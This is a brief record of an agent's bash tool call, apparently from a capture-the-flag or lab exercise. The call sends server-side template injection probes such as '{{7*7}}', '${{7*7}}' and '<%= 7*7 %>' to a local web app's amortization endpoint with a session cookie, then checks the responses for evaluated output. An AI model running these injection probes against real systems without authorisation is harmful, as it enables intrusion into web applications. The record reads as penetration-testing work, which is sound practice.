# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nU='http://127.0.0.1:32932/amortization'\nfor p in '60' '{{7*7}}' '{{7*\"7\"}}' '${{7*7}}' '\u003c%= 7*7 %\u003e' '{{7*7}}x' '60abc' '-1'; do\n  echo \"=== payload: $p\"\n  curl -s -o /tmp/o.html -w 'code=%{http_code} size=%{size_download}\\n' -G \"$U\" --data-urlencode \"term=$p\" -H \"Cookie: $C\"\n  grep -o '49' /tmp/o.html | head -3\n  head -c 600 /tmp/o.html | tail -c 400\n  echo\ndone","timeout":60},"identifier":"probe_amortization_term"}
```

